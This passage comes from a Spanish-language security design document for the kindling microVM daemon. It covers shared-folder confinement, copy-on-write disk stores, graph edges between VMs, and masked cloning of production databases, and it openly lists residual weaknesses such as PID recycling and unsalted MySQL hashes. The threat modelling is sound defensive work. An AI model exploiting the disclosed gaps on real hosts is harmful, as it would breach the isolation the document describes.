  FUSE con el agente, y el agente pide operaciones por ruta al daemon. El agente
  corre dentro, así que la frontera es el daemon (`internal/share`):
  - Solo se sirve lo que el operador permitió: `daemon.share_roots` vacío (el
    defecto) desactiva las carpetas vivas; la ruta se compara resuelta, y nunca
    una que contenga la raíz de datos de kindling ni que esté dentro de ella
    (`<root>/volumes`, aunque `share_roots` cubra su padre). Cada enganche,
    descongelación o reinicio del daemon comprueba que el directorio que abre
    tiene el dispositivo e inodo que se validó: una carpeta cambiada por un
    enlace simbólico se rechaza en vez de servirse.
  - Todo acceso al disco va por `os.Root` (`openat`): ni `..` ni un enlace
    simbólico sacan una operación de la carpeta. Unlink, rmdir, rename y readlink
    trabajan con `*at` sobre el directorio padre abierto por `os.Root`, sin seguir
    el último componente; `open` exige que lo abierto sea un fichero regular. Los
    enlaces del host se leen, pero el host no los sigue nunca: los resuelve el
    kernel del invitado dentro de su propio árbol.
  - Dispositivos, FIFOs y sockets del host no existen para el invitado. LINK y
    MKNOD no existen en el protocolo: el invitado no crea enlaces duros ni
    dispositivos.
  - SYMLINK se acepta, con reglas (`internal/share/symlink.go`), porque sin él
    `npm install` falla en la carpeta (`node_modules/.bin`). Solo vale un enlace
    con destino **relativo** que, resuelto léxicamente desde donde está, quede
    dentro de la carpeta, sin atravesar otro enlace por el camino y creado en un
    directorio cuya ruta tampoco atraviesa enlaces (la regla de los enlaces de
    una copia). Comprobar y crear se ordenan frente a rename y rmdir de la misma
    carpeta, y un rename revalida: un enlace movido se comprueba en su sitio nuevo,
    y un directorio que sube de nivel se recorre (hasta 20 000 entradas) buscando
    enlaces que dejarían de valer; si alguno no vale o es demasiado grande para
    mirarlo, `EXDEV`, y `mv` cae a copiar y borrar, que vuelve a pasar cada enlace
    por la comprobación. Un enlace que no cumple da `EPERM`. Lo que esto no cubre:
    un enlace válido sigue siendo un enlace en el disco del host. El servidor no lo
    sigue nunca, pero una herramienta del host que recorra la carpeta siguiendo
    enlaces llega a donde apunte, que es dentro de la carpeta pero no
    necesariamente donde espera (otro fichero del mismo proyecto).
  - Cada campo se valida: rutas (relativas, limpias, componente ≤ 255, total ≤
    4096), tamaños (lectura y escritura ≤ 128 KiB, tramas ≤ 144 KiB), offsets,
    handles (con la época de su sesión). Por sesión, 16 operaciones en vuelo y
    1024 ficheros abiertos. Por encima de eso hay un **tope de 2048 descriptores
    por máquina** (compartido entre todas las carpetas vivas de esa misma
    máquina, así que 8 carpetas ya no llegan a 8192 entre todas) y un
    respaldo global de 16384 en todo el daemon; una máquina hostil agota su
    propio tope mucho antes de tocar el de las demás.
  - Crear un fichero dentro de la carpeta comprueba primero, con `Lstat`, que no
    exista ya como directorio, enlace simbólico, FIFO o dispositivo (antes solo
    se comprobaba en la ruta sin crear); la creación real siempre pide
    `O_EXCL`, aunque el invitado no lo haya pedido, así que no puede plantar un
    nombre y hacer que una escritura futura del host caiga en algo que no es
    un fichero regular.
  - `ro` se impone en el daemon (`EROFS`), no en el montaje del invitado.
  - Una carpeta `rw` lleva cuota en el daemon: crecimiento neto en bytes
    (`daemon.share_max_mib`, 32 GiB), entradas nuevas (`daemon.share_max_files`,
    1 000 000) y un mínimo libre en el disco del host
    (`daemon.share_min_free_mib`, 1 GiB); pasarse da `ENOSPC` sin tocar nada.
    Sin ella el invitado llenaba el disco del host con escrituras, `truncate` o
    ficheros nuevos (ver docs/compartir.md, «Cuota de las carpetas rw»).
  - Para el invitado todo es de root; no ve uid/gid del host, `chown` no hace
    nada y los modos se recortan a `0777` (sin setuid/setgid/sticky). Lo que crea
    se entrega al dueño de la carpeta.
  - `/share/attach` solo la abre el host: el agente la rechaza si viene de
    loopback o de la propia IP del invitado, y el gateway MCP no la reenvía.
  - Una máquina con carpetas no se convierte en snapshot (409).

Lo que queda: el invitado rw puede escribir cualquier cosa DENTRO de la carpeta
(incluidos ficheros que el host luego ejecute: compartir un directorio en rw es
darle esa confianza); un enlace duro que ya existiera en la carpeta hacia fuera
se sirve como el fichero que es; y el daemon, si es root, lee con sus
permisos lo que haya bajo la carpeta.

### 14. Discos copy-on-write: el almacén (XFS o Btrfs) y su bind en el jail

Con `daemon.cow` (ver [docs/cow.md](docs/cow.md)) el overlay de una instancia creada
desde un dorado puede vivir en un almacén propio con reflink (`$root/cow.xfs`, o
`$root/cow.btrfs` donde el núcleo no tiene XFS; montado por loop en `$root/cow`). Lo que
cambia:

- **El anfitrión no interpreta nada del invitado.** El XFS o el Btrfs lo crea y lo escribe solo el
  kernel del anfitrión; el invitado controla el CONTENIDO de su fichero de overlay, no
  los metadatos del sistema de ficheros que lo contiene. Es la misma superficie que un
  overlay en ext4.
- **El e2fsck del arranque sí lee lo que escribió el invitado** (el ext4 del overlay y de cada
  volumen rw, también en un `put` o al refrescar un puente), y es un parser en C: no corre con los
  privilegios del daemon. Recibe el disco ya abierto (`/dev/fd/3`), sin el entorno del daemon y con
  plazo. En Linux, con el daemon root, el daemon se vuelve a ejecutar como ayudante en namespaces
  nuevos de montajes, red, PID e IPC; monta una raíz de solo lectura con `/usr`, `/lib*`, `/bin` y
  `/sbin` del host, un `/proc` de su propio namespace de PID y `/dev/fd`, hace chroot en ella, baja
  a nobody sin grupos ni capacidades (al que se le cede el disco mientras dura y se le devuelve),
  se pone RLIMIT_AS a 2 GiB y `no_new_privs`, y ejecuta e2fsck. Antes corría con el dueño del disco,
  que con `-run-as` es el usuario del VMM y alcanza los discos de todas las máquinas. Donde la
  jaula no se puede montar (un contenedor sin `CAP_SYS_ADMIN`, AppArmor), se avisa al primer uso,
  `kling doctor` lo dice (`e2fs_confinement`) y corre como nobody en los namespaces de red, PID e
  IPC sin chroot; la prueba se repite pasado un minuto, así que un fallo pasajero no deja el daemon
  sin chroot hasta reiniciarlo. nobody es un uid compartido: mientras dura la revisión, otro proceso
  del host que corra como nobody y llegue a la ruta del disco podría abrirlo (un uid propio para
  e2fsck está pendiente). Sin root, con el usuario del daemon y el tope de memoria. Con
  `kling config set daemon.require_e2fs_jail on` (por defecto off) no se sigue con menos: sin la
  jaula entera (sin chroot, sin root o, en macOS, sin `sandbox-exec`) la orden falla y `kling
  doctor` dice `blocked`. En macOS, con el usuario
  del daemon dentro de un perfil de `sandbox-exec` que no deja red ni leer más que el sistema y
  Homebrew, ni escribir más que su descriptor; macOS no aplica RLIMIT_AS, así que ahí no hay tope de
  memoria. Sin `sandbox-exec` se avisa, `kling doctor` lo dice y, con el daemon como root, se niega
  a correrlo. `resize2fs` (al crecer la imagen de un
  puente) y `debugfs` (inspeccionar imágenes y capas, el `put` sin montar de macOS, el
  `lost+found` de un volumen nuevo) corren igual; `debugfs -w` recibe sus órdenes por la entrada
  estándar y el fichero que copia dentro ya abierto (`/dev/fd/4`). En Linux, un `debugfs` que solo
  lee una imagen legible por grupo corre como nobody con ese grupo, sin cederle el fichero: es una
  base que otros VMM abren por grupo mientras tanto.
- El almacén se monta `nodev,nosuid,noexec` (Btrfs además `nodiscard`), con la raíz y `m/` en 0750 root:grupo del
  VMM (como `machines/`), `bases/` en 0700 root y cada base en 0400: el VMM no puede
  escribir en la copia de la que se clonan las demás instancias.
- **Jail**: a cada VMM se le monta por bind SOLO el directorio de su propio overlay
  (`cow/m/<id>`), nunca el almacén entero. El bind se desmonta antes de borrar el jail,
  y si no se puede desmontar el jail no se borra (un `RemoveAll` a través del bind
  borraría el overlay).
- El daemon no sigue el enlace simbólico de `machines/<id>` (un directorio del VMM)
  para borrar ni para leer el overlay en `commit`: las rutas del almacén salen del id.
- **Permisos del directorio de instancia**: `cow/m/<id>` es `root:grupo-del-VMM` 0750 (el
  VMM solo lo atraviesa) y el FICHERO `overlay.ext4` es `root:grupo-del-VMM` 0660: el VMM
  lo lee y lo escribe por grupo, pero **no es dueño de nada** en el almacén. Así un
  Firecracker comprometido no crea ficheros en su directorio, no puede cambiar el overlay
  por un enlace simbólico y no puede tocar los atributos que el núcleo reserva al dueño
  (ver la cuota, abajo). `runFrom` no le hace `chown` al enlace de `machines/<id>` cuando
  apunta al almacén (el `chown` lo seguiría). Además `commit` (y con él `fork` y `graph snapshot`) abre el overlay con
  `O_NOFOLLOW`, comprueba con `Fstat` sobre el descriptor que es un fichero regular y
  **copia desde ese mismo descriptor** (FICLONE entre descriptores, o una copia dispersa en
  Go con `SEEK_DATA`/`SEEK_HOLE`), sin volver a abrir la ruta: cambiar el overlay por un
  enlace entre la comprobación y la copia no cuela otro fichero en el dorado. El destino se
  crea con `O_EXCL|O_NOFOLLOW` y se cede al VMM con `fchown` sobre el descriptor, porque en
  el jail está en un directorio del VMM; al recuperarlo del jail se exige que sea el mismo
  inodo que escribió el daemon. Si la ruta cambió de fichero durante la copia, la copia se
  descarta igualmente (el dorado no correspondería a la memoria volcada). En macOS el
  clon es `fclonefileat(2)` desde el mismo descriptor: crea el destino él mismo (falla si
  existe, enlace incluido), y el daemon lo abre relativo al directorio con `O_NOFOLLOW` y
  exige fichero regular, un solo enlace (no un hardlink a otro fichero puesto en su
  lugar), dueño el daemon (`CLONE_NOOWNERCOPY`) y el tamaño del origen.
- **Espacio**: el fichero de imagen se reserva entero al crearlo (sin sobreasignar), así
  que el sistema de ficheros no falla por falta de sitio debajo (Btrfs se formatea con
  `-K` y se monta con `nodiscard`: un discard agujerearía el fichero y perdería la
  reserva). Crecer (`kling cow grow`, solo admin) también reserva con `fallocate` antes
  de agrandar el loop y el sistema de ficheros, y solo toca el loop cuyo
  `backing_file` es la imagen del almacén. Una imagen que no monta solo se borra sola si
  es recién creada o si ningún `machines/<id>/overlay.ext4` apunta dentro del almacén, y
  nunca mientras siga montada.
- **Cuota por instancia**: el VMM escribe el fichero de overlay y un Firecracker
  comprometido podría hacerlo crecer hasta llenar el almacén compartido. Cada overlay lleva
  una cuota del núcleo igual a su tamaño lógico más una holgura: en XFS, cuota de proyecto
  (`prjquota`; un id por overlay puesto por ioctl sobre el fichero abierto con
  `O_NOFOLLOW`, límite duro con `xfs_quota`), y en Btrfs, un subvolumen por instancia con
  qgroup. El id de proyecto de XFS lo puede cambiar el DUEÑO del fichero
  (`FS_IOC_FSSETXATTR`, `inode_owner_or_capable`) y por eso el overlay no es del VMM: si lo
  fuera, podría salirse de su cuota o pasarse al proyecto de otra instancia y comerse la
  suya (`TestCuotaXFSNoLaCambiaElVMM` lo comprueba con un proceso sin privilegios: abre y
  escribe por grupo, y el ioctl da EPERM). Un `btrfs subvolume delete` que falla se
  reintenta una vez y, si sigue fallando, se avisa en el log con el comando para borrarlo a
  mano (`RemoveAll` no quita un subvolumen). La cuota se aplica antes de abrir el fichero al
  VMM y, si el almacén la impone
  y no se puede aplicar, la instancia no entra al almacén (cae a copia completa). Sin
  `xfs_quota`/`btrfs`, o con un XFS montado sin `prjquota`, no hay cuota y `kling doctor`
  lo avisa.
  Límite que queda: la cuota es una cota de crecimiento por instancia (XFS y Btrfs cuentan
  lo compartido con la base entero), no una reserva. Muchos invitados que reescriban a la
  vez todo su disco siguen pudiendo agotar el almacén compartido (ENOSPC para las demás);
  se dimensiona con `daemon.cow_store_gib`. Las instancias anteriores a la cuota no la tienen.

### 15. Grafos: cada arista es una autorización, no una red

Un grafo (ver [docs/grafos.md](docs/grafos.md)) deja que un nodo llegue a otro por
aristas declaradas. Nada de eso abre la red entre microVMs:

- **El FORWARD entre namespaces sigue cerrado.** Un nodo llega a otro por un proxy de
  enlace del daemon en el lado host de SU veth: su resolver contesta `<nodo>.graph`
  con la IP del host en ese veth y un DNAT del netns lleva ese puerto al proxy. Las
  reglas que se añaden (DNAT, ACCEPT del FORWARD, el MASQUERADE de `egress none`)
  tienen todas como destino esa IP; ningún paquete del invitado sale hacia otro netns.
  En el host, INPUT solo admite además el rango de los proxies de enlace
  (5400-5463) desde los veth.
- **La dirección no se fija ni se acepta nunca.** En cada conexión aceptada, el
  proxy pregunta al manager, que comprueba bajo su candado: la máquina de origen es la
  del nodo (ID exacto, `kling.graph` y `kling.graph.node`), el grafo tiene la arista
  (origen, destino, tipo, puerto), la máquina del destino es la que el grafo dice, lleva
  sus etiquetas y expone el puerto. Solo entonces da la IP de su netns, y aun así el
  proxy exige que sea un destino de kindling. Ni la API ni el fichero aceptan una
  dirección; el mismo diseño que el attach de Postgres (§7).
- **Ningún invitado fabrica ni cambia aristas.** Las aristas viven en el daemon
  (`store/graph/<id>.json`, que `/store` deja leer pero no escribir: 403). Las
  etiquetas `kling.graph*` las pone solo el daemon: `run`, `sandbox`, el fork de un
  sandbox y `PUT labels` las rechazan, y `commit` las quita de la plantilla.
- **DNS acotado.** El resolver de un nodo con aristas sirve solo los `*.graph` de SUS
  aristas (y de sus credenciales); cualquier otro `*.graph` es NXDOMAIN en todos los
  modos, sin reenviarse. En `egress none` todo lo demás es NXDOMAIN: se arranca un
  resolver solo para esto, que no reenvía nada a ningún sitio. En `internet`, el DNS
  del invitado pasa a reenviarse desde el host (con los mismos topes de tasa y de
  consultas en vuelo) en vez de salir directo.
- **Forks y snapshots no se cruzan.** Las aristas se resuelven por (grafo, nodo) y el
  ID del grafo va en la comprobación: una copia tiene otro ID y otras máquinas, así
  que no alcanza nunca al original ni el original a ella. El snapshot y el fork pausan
  los nodos y cortan las sesiones hacia ellos antes de volcar: ninguna sesión TCP
  sobrevive a una restauración. Los mismos marcadores de credenciales se entregan a
  cada copia (el invitado los tiene en memoria), apuntados a su propio grafo; un nodo
  con credenciales que no son de sus aristas no se ramifica. Un volumen en escritura
  (en cualquier nodo, instanciado o no) tampoco: dos escritores sobre un ext4 lo
  corrompen, así que el fork se rechaza (409) antes de pausar nada; en solo lectura se
  comparte. Los volúmenes se sueltan con el invitado en marcha antes de la pausa, como
  en `commit`: la caché de ext4 de un disco que no viaja con el volcado no entra en la
  memoria de la plantilla.
- **Las plantillas de `graph snapshot` son persistentes y llevan marcadores en su
  RAM.** A diferencia de las temporales de un fork, no se borran solas: quedan como
  plantillas normales (`<N>-<nodo>-<gen>`) hasta un `kling template rm`. El `mem.file`
  de un nodo con aristas `credential` contiene los marcadores que el invitado tenía en
  memoria (en su entorno, en la memoria de su aplicación). **No son las claves**: la
  clave nunca entra al invitado ni al volcado, y la plantilla no se lleva ni el almacén
  de credenciales del nodo ni su registro en el proxy. Un marcador solo vale en el proxy
  de la máquina a la que se entregó y mientras siga registrado ahí; una instancia creada
  con `run -from` de esa plantilla despierta con marcadores que su propio proxy no
  conoce, así que son inertes (la conexión con ellos no recibe la clave). Aun así, la
  plantilla es una foto de la memoria del invitado y se trata como tal: legible solo
  por root y el grupo del VMM (como cualquier dorado), y a borrar cuando ya no haga
  falta.
- **Tormenta acotada.** 16 conexiones a la vez por arista (la siguiente se cierra en el
  acto), un solo despertar en vuelo por nodo y 64 conexiones esperándolo como mucho;
  por encima, rechazo y una línea `busy` en la auditoría. Un despertar que no cabe
  en memoria es `no_capacity`, no un OOM.
- **Mantener despierto a un nodo exige su arista.** `idle_freeze` se renueva solo con
  las conexiones que pasan la puerta de una arista hacia ese nodo; las rechazadas no
  tocan su reloj. Un nodo sin arista no puede impedir que otro se congele; uno con ella
  sí, conectando cada menos de N segundos (es el uso que la arista autoriza, y cuesta lo
  que la memoria de ese nodo).
- **Las claves de las aristas `credential`** viajan una vez en `POST /graphs`, nunca
  salen por la API y se guardan cifradas (`<id>.secrets.enc`, AES-GCM con la clave del
  almacén de credenciales y el grafo como dato autenticado: copiadas a otro grafo no se
  abren).

- **Las carpetas de las aristas `share` son del daemon.** Viven en
  `$KLING_ROOT/graph-shares/<grafo>` (0700), fuera del almacén que lee `/store`, y se
  borran con el grafo. Se montan sin pasar por `daemon.share_roots` solo porque el
  permiso viaja en el contexto interno con el que el manager arranca ESE nodo (la ruta
  exacta de cada carpeta de sus aristas); una petición de `run` o `sandbox` con la misma
  ruta pasa por `share_roots` como cualquier otra y se rechaza. El dueño la monta `rw` y
  quien la ve, `ro` salvo que la arista diga `rw`. Un grafo con `share` no se vuelca
  (snapshot ni fork, 409), por el mismo motivo que `commit` no toma una máquina con
  `-share`.
- **`depends` no abre nada.** Solo ordena arranques y, con `port`, el daemon comprueba
  que el puerto del destino contesta: en Linux marcando desde el host a la IP de su netns
  (lo que ya hace con cualquier invitado), en macOS preguntando al `kling-vz` del
  destino por su socket de API (`GET /kling/probe`, el mismo sondeo que `exec`), sin
  abrir ningún reenvío ni dar una dirección. El 8080 del agente no vale tampoco aquí.
- **No hay arista `mcp`.** El puente MCP escucha solo en el 8080, junto al agente; una
  arista a él daría `exec` sobre el servidor. Se rechaza al validar.

Lo que queda: el tramo del proxy de enlace al destino va en claro por el host, como el
attach de Postgres (las credenciales exigen SCRAM; un `link` es TCP crudo y su
protocolo es cosa de la aplicación).

**En macOS: el broker de enlaces** (`pkg/linkbroker`, `internal/machine/broker*.go`,
`vz/internal/grafo`). Allí la red de cada invitado vive en su `kling-vz`, un proceso
confinado que no conoce a las demás máquinas, y todos los invitados se alcanzan por
reenvíos del loopback (`127.0.0.1`, rango reservado 29000-29999). Las aristas (y
`kling db attach`, arriba en §7) llegan a otra máquina así:

- **`kling-vz` pide la arista, no una dirección.** El DNS de su pila contesta los
  `<nodo>.graph` de SUS aristas con la pasarela (NXDOMAIN para cualquier otro
  `*.graph`, en todos los modos), y una conexión del invitado a la pasarela en el
  puerto de una arista `link` (o al proxy de Postgres de una `credential`) se convierte
  en una petición al daemon: `{kind: link, host: api.graph, port: 8081}` o `{kind:
  machine, machine: <id>, owner, port}`. El daemon no acepta campos que no conoce: una
  petición con una dirección se rechaza.
- **Quién pregunta lo dice el kernel, no la petición.** El broker escucha en un socket
  Unix de un directorio privado del usuario (`/tmp/kling-<uid>/`, 0700, comprobado), y
  el perfil de sandbox de `kling-vz` solo le deja conectar a ese socket. El daemon
  identifica al que llama con lo que pone el kernel al conectar: su UID
  (`LOCAL_PEERCRED`) tiene que ser el del daemon, su PID (`LOCAL_PEERPID`) tiene que ser
  un proceso cuyo ejecutable es el `kling-vz` con el que el daemon arranca las máquinas
  (`proc_pidpath`, por la llamada `proc_info`, sin cgo) y el VMM de exactamente una
  máquina; y solo resuelve aristas de ESA máquina, con
  las mismas comprobaciones que en Linux bajo su candado (`comprobarAristaLocked`,
  `comprobarCopiaLocked`). Una credencial hacia otra máquina se atiende además solo si
  está en el almacén de la máquina que pregunta.
- **El daemon marca y entrega el socket conectado** (SCM_RIGHTS), en vez de devolver
  la dirección del reenvío: entre esa respuesta y el dial de `kling-vz` el destino
  podría congelarse y otra máquina heredar su puerto (el TOCTOU que el diseño evita),
  y habría que dejar a `kling-vz` marcar a los reenvíos de otros, que `upstream.go` le
  prohíbe. Tras marcar, el daemon vuelve a mirar bajo su candado que el destino sigue
  en marcha con el mismo reenvío; si no, no entrega nada. El 8080 se rechaza también
  aquí.
- **Cortar no necesita un canal hacia `kling-vz`.** La conexión Unix de cada petición
  queda abierta como arrendamiento de la sesión, y el daemon guarda su copia del socket
  TCP: al congelar, pausar, parar o borrar el destino (o al cambiar las etiquetas de
  `kling db` del origen) hace `shutdown`, que corta los dos lados aunque `kling-vz` no colabore, y
  cierra el arrendamiento. Si el daemon se reinicia, `kling-vz` ve caer el arrendamiento
  y corta la sesión: ninguna sobrevive sin alguien que la pueda invalidar.
- **Acotado.** 16 conexiones a la vez por arista en `kling-vz`, 1024 sesiones por
  máquina de origen y 4096 conexiones al broker en el daemon; una petición tiene 5 s
  para llegar. Una conexión cuyo PID aún no es de ninguna máquina (un arranque o un
  thaw en curso) espera hasta 15 s, pero solo 64 a la vez: la siguiente se rechaza en el
  acto, y ni el UID ni el ejecutable equivocados llegan a esperar.

Lo que queda en macOS: la identidad por PID supone que el PID que el daemon apuntó es
el del `kling-vz` vivo. Si ese proceso muriera y su PID lo reciclara otro proceso del
mismo usuario antes de que el vigilante lo note, ahora solo pasaría si ese otro proceso
es también el ejecutable `kling-vz` del daemon (otro programa se rechaza por su ruta),
y un `kling-vz` recién lanzado es de otra máquina, que el daemon apunta con su propio
PID. Aun así no hay un identificador que no se recicle (el `audit_token` con su
contador de versión de PID pide `getsockopt(LOCAL_PEERTOKEN)` y compararlo con el del
proceso lanzado, que solo da libproc/cgo). Es el mismo usuario que ya puede hablar con
el socket del daemon, así que no cruza la frontera de §1. Entre el dial del daemon y la segunda comprobación hay un instante en
el que un reenvío muerto podría haberlo reabierto otra máquina; la segunda comprobación
lo detecta si el daemon ya sabe que el destino cambió.

**El puerto del agente de invitado (8080) nunca es destino de una arista.** El agente no
autentica (confía en que solo el host le habla) y sirve `exec`, ficheros y volúmenes; el
proxy de enlace marca desde el host. Desde dentro del propio invitado (loopback, sus
direcciones, un CID de vsock que no sea el 2) todo salvo `/healthz` contesta 403. Una arista `link` o `credential` al 8080 se rechaza
en `ValidateGraph` y, como defensa en profundidad, en `comprobarAristaLocked` en cada
conexión (grafos guardados antes de la validación); en macOS, además, en el broker y en
`kling-vz` al recibir las aristas. Encontrado por el e2e real.

### 16. `kling db clone`: datos de producción, enmascarados antes de salir de la microVM

`kling db clone <url> -mask REGLAS` (ver [docs/db.md](docs/db.md#copia-de-producción-enmascarada-clone))
hace un golden de una base de producción. Es lo más delicado de `kling db`: un
enmascarado mal hecho filtra datos. Qué garantiza:

- **La contraseña de producción no entra en ninguna microVM ni en argv.** Se lee de
  `PGPASSWORD` o de stdin (una URL con contraseña se rechaza), va al proxy de
  credenciales de Postgres de la máquina de construcción por el cuerpo de una petición
  al daemon (§7) y el invitado solo recibe un marcador. Hacia el servidor, TLS
  verify-full por defecto; sin TLS (`sslmode=disable`), solo SCRAM-SHA-256.
- **Solo lectura.** Antes de arrancar la máquina de construcción y de dar la credencial
  al proxy, `kling-db` comprueba el rol desde el host, conectando él mismo al servidor
  con la misma dirección y el mismo TLS (no se fía de lo que diga el invitado; el proxy
  solo fija rol y base): un superusuario se rechaza siempre y un rol que puede escribir
  en alguna tabla, salvo `-allow-writer`.
  `pg_dump` además lee en una transacción `READ ONLY`.
- **Lo sin enmascarar no toca el disco del host.** `pg_dump` corre dentro de la máquina
  de construcción y se restaura por una tubería en un Postgres cuyo directorio de datos
  es un tmpfs del invitado (sin swap en el invitado: si la hay, se niega). El overlay de
  esa máquina (un fichero del host) no recibe datos, y la máquina tiene `-on-ttl remove`:
  si `kling-db` muere, se borra al vencer en vez de congelarse (congelar guardaría su RAM
  en disco).
- **Enmascarado todo o nada.** Una transacción con los disparadores apagados
  (`session_replication_role = replica`: un disparador de auditoría no copia valores
  viejos a otra tabla), un `UPDATE` por tabla y una comprobación, fila a fila, de que
  ninguna columna enmascarada conserva un valor viejo. Cualquier fallo deshace la
  transacción, destruye la máquina y no deja golden.
- **Hash con sal secreta por construcción** (256 bits de `crypto/rand`, solo en el SQL
  del enmascarado, por stdin; nunca en disco, en el golden ni en el informe): el mismo
  valor da el mismo resultado dentro de una construcción (joins y claves foráneas
  siguen casando) y, sin la sal, no se puede comprobar un valor adivinado (un correo
  conocido) contra su enmascarado. Entre construcciones cambia.
- **El golden no es la máquina de construcción.** Un `UPDATE` deja las versiones viejas
  de las filas en las páginas y en el WAL; por eso se vuelca el cluster YA enmascarado y
  el golden se construye con `db-golden.sh` en una máquina nueva con `egress none`, sin
  credencial ni ruta a producción. El golden no contiene ni una página ni un byte de RAM
  que haya visto un dato sin enmascarar.
- **Bloqueo por defecto.** Una columna sospechosa por su nombre (datos personales en
  inglés, español, portugués y francés, y credenciales: `password_hash`, `api_key`,
  `access_token`, `client_secret`, `totp_seed`, `salt`…) o por su tipo (`jsonb`,
  `hstore`, `tsvector`, geométricos, arrays de texto, direcciones de red) sin regla
  para la construcción; una regla que no casa con ninguna columna, también (una errata
  no deja una columna sin tratar en silencio).
- **Errores e informe sin valores.** Los psql del volcado, del catálogo y del
  enmascarado corren con `VERBOSITY=sqlstate` (el código, no el mensaje que citaría el
  valor que falló), del `pg_dump` solo se enseñan sus líneas `pg_dump:` y el informe no
  tiene un solo campo en el que quepa un valor: nombres, tipos de regla y recuentos.

Qué **no** garantiza:

- **La detección es heurística.** Por nombre y tipo, no por contenido: un correo dentro
  de una columna de texto con un nombre neutro (`summary`) pasa si nadie pone regla
  (`-strict` obliga a decidir sobre toda columna de texto, JSON o array). Un `tsvector`
  mantenido por disparador no se regenera al enmascarar su fuente (los disparadores
  van apagados): necesita su propia regla, y el clon la exige. `keep` y `-allow-unmasked` son
  decisiones de quien construye, y el informe las deja escritas.
- **Enmascarar no es anonimizar.** Los tipos con hash conservan la igualdad (quién
  comparte correo con quién), las columnas sin regla (fechas, importes, ciudades) siguen
  ahí y, cruzadas, pueden reidentificar a alguien. El golden se trata como datos
  internos, no como públicos.
- **El volcado enmascarado pasa por el disco del host** (0600, en un directorio 0700,
  borrado al terminar) mientras `db-golden.sh` lo carga: lo mismo que acaba en el golden.
  La copia al host lleva tope de tamaño (`-max-dump`, 8G por defecto) y un plazo de una
  hora: una máquina de construcción que no pare de escribir no llena el disco del host.
- **La comprobación de solo lectura necesita alcanzar el origen desde donde corre
  `kling db clone`.** La hace `kling-db`, no el invitado (su respuesta sobre el rol ya no
  cuenta), así que un origen que no se alcance desde ahí no se puede clonar.
- **La RAM del invitado es memoria del host.** El tmpfs vive en la memoria del proceso
  del VMM; con swap en el host, el sistema operativo podría llevarla a disco. Un host
  para esto: sin swap o con swap cifrada. Las máquinas ociosas solo van a la swap por
  decisión de kindling si es zram, que no llega a disco (`daemon.idle_reclaim=auto`);
  con `on`, a la que haya.
- **El rol es el límite en producción.** La comprobación de solo lectura mira privilegios
  de tabla y `rolsuper`; no ve funciones `SECURITY DEFINER` ni otros caminos de
  escritura. Dale un rol que de verdad solo lea.
- El tramo entre el invitado y el proxy va en claro dentro de la máquina (como en §7), y
  el del proxy al servidor, en claro si se eligió `sslmode=disable`.

**`kling db slice`** (una tabla, sus filas relacionadas y el resto del esquema vacío; ver
[docs/db.md](docs/db.md#una-tabla-de-producción-slice-y-observación)) es `clone` con otro
relleno y hereda todo lo anterior: misma máquina, misma credencial en el proxy, misma
comprobación del rol, mismo enmascarado (con las mismas reglas, también para las tablas
vacías) y mismo golden en una máquina nueva. Lo propio:

- **Solo lectura en producción**: `pg_dump --schema-only`, una consulta del catálogo y
  una sola sesión en `REPEATABLE READ READ ONLY` con `\copy (SELECT ...) TO PROGRAM`.
  Las consultas las arma `kling-db` con nombres citados por el propio catálogo
  (`quote_ident`); un nombre con caracteres de control, barras invertidas o comillas
  (simples o dobles, que irían dentro del metacomando `\copy`) cerca de la
  tabla detiene la construcción, y `-table` solo admite `[esquema.]nombre` sin comillas.
- **Lo sin enmascarar sigue sin tocar un fichero**: cada `\copy` va por una tubería a un
  psql del Postgres del tmpfs (`COPY FROM` con `session_replication_role = replica`, sin
  disparadores ni comprobaciones de claves foráneas al cargar). En el tmpfs solo se
  escriben los cargadores, que llevan nombres, no datos.
- **Claves foráneas**: las que lo cargado no cumple quedan `NOT VALID` (o fuera, en una
  particionada) y el informe lo dice; no se inventan ni se borran filas.

**`kling db observe`** activa en una copia `log_min_duration_statement = 0` para la base de
la aplicación. Consecuencia: **el log de Postgres de la copia pasa a llevar SQL**, con sus
literales (lo que `kling db audit` daba por hecho que no pasaba; audit sigue leyendo solo
los mensajes de conexión). Para acotarlo: sin los parámetros enlazados
(`log_parameter_max_length = 0`), sin las sesiones del superusuario (así la rotación de
la clave no llega al log), solo en la copia (el golden no cambia) y el informe normaliza
las sentencias sin imprimir un literal. Úsalo en copias de goldens enmascarados y
apágalo (`-off`) al terminar; un fork o un snapshot de una copia observada hereda los
ajustes.

### 17. `kling db` con MySQL/MariaDB: la clave de cada copia no entra en el invitado

Las copias de una plantilla MariaDB (`scripts/db-golden-mysql.sh`, ver
[docs/mysql.md](docs/mysql.md)) siguen la regla de las de Postgres: la clave de cada
copia se genera en el host y vive solo ahí (`copies/<id>/password`, 0600), y al invitado
va **su hash** de `mysql_native_password` por stdin, al cliente de root por el socket
local (root solo entra por `unix_socket`, desde el propio invitado). En la misma sesión
se comprueba que `mysql.user` guarda ese hash; si no, la copia se destruye. La clave de
la plantilla tampoco entra: su hash se calcula en el host (`openssl` o `python3`; sin
ellos el script se niega) y no hay camino en claro.

Qué implica el hash elegido: `mysql_native_password` es SHA-1 doble y sin sal. Quien lea
el hash de una copia (su disco, su RAM o su snapshot son del host) puede atacarlo por
diccionario, y con él y un intercambio observado podría entrar sin la clave; con una
clave de 192 bits aleatorios el diccionario no sirve, y el disco de la copia ya lleva
los datos, que valen más que la clave. `caching_sha2_password` (con sal y 5000 rondas)
queda pendiente hasta poder validarlo contra un servidor real.

La plantilla: sin cuentas anónimas, sin `root` ni `mysql` fuera de `localhost`, sin base
`test`, `local-infile = 0`, `secure-file-priv` en un directorio vacío, sin log general
(ni SQL ni datos en disco) y `server_audit` solo con `CONNECT` (`FORCE_PLUS_PERMANENT`).
Las migraciones corren como root: lo que creen con `DEFINER` corre como root, y
`kling db doctor` lo avisa (`MY020`).

### 18. `kling db class`, `report` y `branch`: lo que queda en el host

- **`class`** no imprime ninguna clave: por copia, dirección, usuario y base. Las DSN con
  clave solo salen con `-passwords FICHERO`, a un fichero **0600** escrito aparte y
  renombrado (un enlace en esa ruta se sustituye, no se sigue); `-passwords -` se
  rechaza. `ls`, `reset` y `rm` solo tocan copias con `kling.db.class=<prefijo>` **y** el
  `-owner` pedido, y un nombre ajeno a la clase no se crea encima ni se borra.
- **`report`** guarda la definición en `reports/<nombre>.json` (0600, directorio 0700,
  leída como una contraseña: normal, del usuario, sin permisos para otros) y **ninguna
  clave**: la de la API sale del entorno de quien ejecuta (cron o systemd: un
  `EnvironmentFile` 0600, nunca la línea del crontab). La definición es el consentimiento
  de `ask -yes`: al cargarla se repiten todas las comprobaciones de `ask`, y
